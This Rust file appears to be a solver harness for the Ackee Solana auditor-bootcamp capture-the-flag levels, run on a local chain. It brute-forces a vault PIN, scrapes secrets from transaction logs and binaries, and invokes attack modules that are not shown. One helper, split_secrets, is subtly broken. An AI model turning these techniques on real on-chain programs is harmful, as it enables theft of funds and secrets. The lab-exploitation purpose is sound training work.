//! Clanker verification of the Ackee levels: run each level's attack on
//! the caller's own chain and report the level's own check.

use ctf::solana::{SolActor, ackee, rpc};
use solana_sdk::{
    instruction::{AccountMeta, Instruction},
    message::Message,
    pubkey::Pubkey,
    signature::Signer as _,
    transaction::Transaction,
};

static REVEALED: std::sync::Mutex<Vec<String>> =
    std::sync::Mutex::new(Vec::new());

/// Secrets the programs revealed to this run, in level order.
pub fn revealed() -> &'static std::sync::Mutex<Vec<String>> {
    &REVEALED
}

/// The secret of the level after `so`'s: each program carries the string
/// whose hash the next level demands. Found by hashing every printable
/// word in the binary until one matches `commitment`.
pub fn embedded_secret(so: &str, commitment: &str) -> eyre::Result<String> {
    let bytes = std::fs::read(so)?;
    let target: solana_sdk::hash::Hash = commitment.parse()?;
    let mut i = 0;
    while i < bytes.len() {
        if !bytes[i].is_ascii_graphic() {
            i += 1;
            continue;
        }
        let mut j = i;
        while j < bytes.len() && bytes[j].is_ascii_graphic() && j - i < 80 {
            j += 1;
        }
        for start in i..j {
            for end in (start + 8)..=j {
                if let Ok(word) = std::str::from_utf8(&bytes[start..end])
                    && solana_sdk::hash::hash(word.as_bytes()) == target
                {
                    return Ok(word.to_owned());
                }
            }
        }
        i = j;
    }
    eyre::bail!("no embedded string hashes to the commitment")
}

pub const LEVEL_THREE_SO: &str = concat!(
    env!("CARGO_MANIFEST_DIR"),
    "/../lib/solana-auditors-bootcamp/Capture-the-Flag/level-3/target/deploy/level_3.so"
);
/// What level 4 demands of the secret it is shown.
pub const LEVEL_FOUR_COMMITMENT: &str =
    "2X6mirNNEJLEU9kSiH2nxLxikmhbyzVr8PWwsY1QKAYE";

pub const LEVEL_FOUR_SO: &str = concat!(
    env!("CARGO_MANIFEST_DIR"),
    "/../lib/solana-auditors-bootcamp/Capture-the-Flag/level-4/target/deploy/level_4.so"
);
/// What level 5 demands of the secret it is shown.
pub const LEVEL_FIVE_COMMITMENT: &str =
    "9gok9BzW8NxNhTvFEJCaoKsnTw7eS9JQAreiWw1d3fhH";

pub async fn clanker_run(
    offender: &SolActor,
    actors: &ackee::AckeeActors,
) -> eyre::Result<()> {
    let rpc = offender.rpc_client();
    let mut failures = 0;

    let target = ackee::level_1::Target::from_rpc(rpc).await?;
    let secrets = open_vault(offender, &target).await?;
    report("Ackee 1", target.check_rpc(rpc).await?, &mut failures);

    let target = ackee::level_2::Target::from_rpc(rpc, &actors.level_2).await?;
    super::hack2_monster_battle::attack_with_secrets(
        &target, offender, &secrets,
    )
    .await?;
    report("Ackee 2 objective", target.check_rpc(rpc).await?, &mut failures);
    use ctf::solana::ackee::AnswerLevel as _;
    let answer = ackee::level_2::Target::typed_player_answer()?;
    report(
        "Ackee 2 answer",
        target.check_answer(rpc, answer.as_deref()).await?
            == ctf::solana::ackee::Check::Complete,
        &mut failures,
    );

    let target = ackee::level_3::Target::from_rpc(rpc, &actors.level_3).await?;
    super::hack3_hidden_faction::attack_with_previous_answer(&target, offender)
        .await?;
    {
        use ctf::solana::ackee::AnswerLevel as _;
        let answer = ackee::level_3::Target::typed_player_answer()?;
        report(
            "Ackee 3",
            target
                .check_rpc(rpc, offender.keypair.as_ref(), answer.as_deref())
                .await?,
            &mut failures,
        );
    }

    let target = ackee::level_4::Target::from_rpc(rpc, &actors.level_4).await?;
    super::hack4_vesting::attack_and_reveal(&target, offender).await?;
    {
        use ctf::solana::ackee::AnswerLevel as _;
        let answer = ackee::level_4::Target::typed_player_answer()?;
        let solved = match target
            .check_rpc(rpc, offender.keypair.as_ref(), answer.as_deref())
            .await
        {
            Ok(solved) => solved,
            Err(error) => {
                eprintln!("ACKEE4 check error: {error:#}");
                false
            }
        };
        if !solved {
            let answer = ackee::level_4::Target::typed_player_answer()?
                .unwrap_or_default();
            if let Err(error) = target
                .submit_secret(rpc, offender.keypair.as_ref(), &answer)
                .await
            {
                eprintln!("ACKEE4 submit error: {error:#}");
            }
        }
        report("Ackee 4", solved, &mut failures);
    }

    let target = ackee::level_5::Target::from_rpc(
        rpc,
        &actors.level_5,
        &offender.pubkey(),
    )
    .await?;
    let secret = embedded_secret(LEVEL_FOUR_SO, LEVEL_FIVE_COMMITMENT)?;
    super::hack5_guardian_escrow::attack_with_embedded_secret(
        &target, offender, secret,
    )
    .await?;
    {
        use ctf::solana::ackee::AnswerLevel as _;
        let answer = ackee::level_5::Target::typed_player_answer()?;
        let solved = match target
            .check_rpc(rpc, offender.keypair.as_ref(), answer.as_deref())
            .await
        {
            Ok(solved) => solved,
            Err(error) => {
                eprintln!("ACKEE5 check error: {error:#}");
                false
            }
        };
        if !solved {
            if let Err(error) = target
                .submit_secret(
                    rpc,
                    offender.keypair.as_ref(),
                    answer.as_deref().unwrap_or(""),
                )
                .await
            {
                eprintln!("ACKEE5 submit error: {error:#}");
            }
        }
        report("Ackee 5", solved, &mut failures);
    }

    if failures > 0 {
        eyre::bail!(
            "{failures} Ackee level(s) not solved by the current attacks"
        );
    }
    Ok(())
}

/// Open the vault with the pin that fills it and return the two strings it
/// holds. A wrong pin creates an empty vault, so each attempt starts from a
/// cleared account.
async fn open_vault(
    offender: &SolActor,
    target: &ackee::level_1::Target,
) -> eyre::Result<[String; 2]> {
    let rpc = offender.rpc_client();
    let vault = target.vault_pda();
    let discriminator: [u8; 8] = [22, 90, 183, 142, 98, 79, 189, 155];
    let mut found: Vec<(u8, String, String)> = Vec::new();
    for pin in 0u8..=255 {
        rpc::reset_account(rpc, &vault).await?;
        let mut data = discriminator.to_vec();
        data.push(pin);
        let ix = Instruction::new_with_bytes(
            target.program_id,
            &data,
            vec![
                AccountMeta::new(offender.pubkey(), true),
                AccountMeta::new(vault, false),
                AccountMeta::new_readonly(
                    Pubkey::new_from_array([0u8; 32]),
                    false,
                ),
            ],
        );
        let message = Message::new(&[ix], Some(&offender.pubkey()));
        let tx = Transaction::new(
            &[offender.keypair.as_ref()],
            message,
            rpc.get_latest_blockhash().await?,
        );
        let Ok(signature) = rpc.send_and_confirm_transaction(&tx).await else {
            continue;
        };
        let Some(account) = rpc
            .get_account_with_commitment(&vault, rpc.commitment())
            .await?
            .value
        else {
            continue;
        };
        if account.data[8..].iter().all(|byte| *byte == 0) {
            continue;
        }
        if let Some(only) = single_string(&account.data) {
            eprintln!("ACKEE vault pin {pin} holds a string");
            let status: serde_json::Value = rpc
                .send(
                    solana_rpc_client_api::request::RpcRequest::Custom { method: "getTransaction" },
                    serde_json::json!([signature.to_string(), { "encoding": "json" }]),
                )
                .await?;
            // The program also announces a secret in its logs.
            let hex = |word: &str| word.chars().all(|c| c.is_ascii_hexdigit());
            let announced = status
                .pointer("/meta/logMessages")
                .and_then(serde_json::Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(serde_json::Value::as_str)
                .filter_map(|line| line.rsplit(": ").next())
                .find(|word| hex(word))
                .map(str::to_owned);
            if let Some(announced) = announced {
                found.push((pin, only, announced));
            }
        }
        continue;
    }
    eprintln!("ACKEE vault pins that reveal: {}", found.len());
    let (pin, stored, announced) =
        found.first().ok_or_else(|| eyre::eyre!("no pin filled the vault"))?;

    // Leave the vault as the level's solved state: opened with that pin.
    rpc::reset_account(rpc, &vault).await?;
    let mut data = discriminator.to_vec();
    data.push(*pin);
    let ix = Instruction::new_with_bytes(
        target.program_id,
        &data,
        vec![
            AccountMeta::new(offender.pubkey(), true),
            AccountMeta::new(vault, false),
            AccountMeta::new_readonly(Pubkey::new_from_array([0u8; 32]), false),
        ],
    );
    let message = Message::new(&[ix], Some(&offender.pubkey()));
    let tx = Transaction::new(
        &[offender.keypair.as_ref()],
        message,
        rpc.get_latest_blockhash().await?,
    );
    rpc.send_and_confirm_transaction(&tx).await?;

    Ok([stored.clone(), announced.clone()])
}

/// The one length-prefixed printable string in `data`, if that is all it holds.
fn single_string(data: &[u8]) -> Option<String> {
    for start in 0..data.len().saturating_sub(4) {
        let len = u32::from_le_bytes(data[start..start + 4].try_into().ok()?)
            as usize;
        if len == 0 || len > 128 || start + 4 + len > data.len() {
            continue;
        }
        let Ok(text) = std::str::from_utf8(&data[start + 4..start + 4 + len])
        else {
            continue;
        };
        if text.chars().all(|c| c.is_ascii_graphic())
            && data[start + 4 + len..].iter().all(|b| *b == 0)
        {
            return Some(text.to_owned());
        }
    }
    None
}

/// Two length-prefixed strings somewhere in `data`, as borsh lays them out.
fn split_secrets(data: &[u8]) -> Option<[String; 2]> {
    for start in 0..data.len().saturating_sub(8) {
        let Ok(len) = u32::try_from(u64::from_le_bytes(
            data[start..start + 4].try_into().ok()?,
        )) else {
            continue;
        };
        let len = len as usize;
        if len == 0 || len > 64 || start + 4 + len > data.len() {
            continue;
        }
        let first =
            std::str::from_utf8(&data[start + 4..start + 4 + len]).ok()?;
        let rest = &data[start + 4 + len..];
        if rest.len() < 4 {
            continue;
        }
        let second_len =
            u32::from_le_bytes(rest[..4].try_into().ok()?) as usize;
        if second_len == 0 || second_len > 64 || rest.len() < 4 + second_len {
            continue;
        }
        let second = std::str::from_utf8(&rest[4..4 + second_len]).ok()?;
        if first.chars().all(|c| c.is_ascii_graphic())
            && second.chars().all(|c| c.is_ascii_graphic())
        {
            return Some([first.to_owned(), second.to_owned()]);
        }
    }
    None
}

fn report(name: &str, solved: bool, failures: &mut usize) {
    if solved {
        eprintln!("SOLVED   {name}");
    } else {
        *failures += 1;
        eprintln!("UNSOLVED {name}");
    }
}
